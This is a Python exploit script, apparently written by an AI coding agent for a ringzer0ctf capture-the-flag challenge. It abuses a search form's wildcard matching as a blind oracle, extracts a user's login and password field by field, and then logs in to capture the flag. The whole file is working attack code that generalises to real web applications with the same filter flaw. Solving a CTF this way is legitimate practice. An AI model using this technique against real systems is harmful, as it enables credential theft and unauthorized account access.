#!/usr/bin/env python3
import html
import re
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"
ORG = "The Rabbit Hole Farm"
ALPHABET = string.ascii_lowercase + string.ascii_uppercase + string.digits + "-"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def post(data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-farmer3-alice-recover/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.read().decode("utf-8", errors="replace")


def names(text):
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def oracle(field, pattern):
    text = post({"search": "search", "user##organization": ORG, field: pattern})
    return ORG in names(text)


def max_len(field, limit=80):
    best = 0
    for n in range(1, limit + 1):
        if oracle(field, "_" * n):
            best = n
        else:
            return best
    return best


def substrings(field, length):
    by_len = {}
    prev = [""]
    for n in range(1, length + 1):
        vals = []
        for prefix in prev:
            for ch in ALPHABET:
                s = prefix + ch
                if oracle(field, s):
                    vals.append(s)
        by_len[n] = vals
        print(f"{field} substr_len={n} count={len(vals)} vals={vals[:80]}", flush=True)
        if n >= 3 and len(vals) == 0:
            break
        prev = vals
        # For length >= 4 the value should be recoverable from overlaps; avoid an unnecessary full recovery.
        if n >= 4 and len(vals) <= max(1, length - n + 1):
            break
    return by_len


def assemble_from_ngrams(length, grams):
    if length <= 2:
        return grams.get(length, [])
    n = max(k for k in grams if k >= 2 and grams[k])
    parts = set(grams[n])
    for _ in range(n, length):
        nxt = set()
        for s in parts:
            for g in grams[n]:
                if s[-(n - 1):] == g[: n - 1]:
                    nxt.add(s + g[-1])
        parts = nxt
    return sorted(x for x in parts if len(x) == length)


def try_login(login_value, password_value):
    text = post({"login": "login", "user##login": login_value, "user##password": password_value})
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    return "Invalid credentials" not in c, flags, c[:1000]


def main():
    recovered = {}
    for field in ["user##login", "user##password"]:
        length = max_len(field)
        print(f"{field} length={length}", flush=True)
        grams = substrings(field, length)
        candidates = assemble_from_ngrams(length, grams)
        print(f"{field} candidates={candidates}", flush=True)
        recovered[field] = candidates
    for login_value in recovered["user##login"]:
        for password_value in recovered["user##password"]:
            ok, flags, snippet = try_login(login_value, password_value)
            print(f"LOGIN login={login_value!r} password={password_value!r} ok={ok} flags={flags}")
            print(snippet[:500])
            if flags:
                return 0
            time.sleep(0.1)


if __name__ == "__main__":
    sys.exit(main())
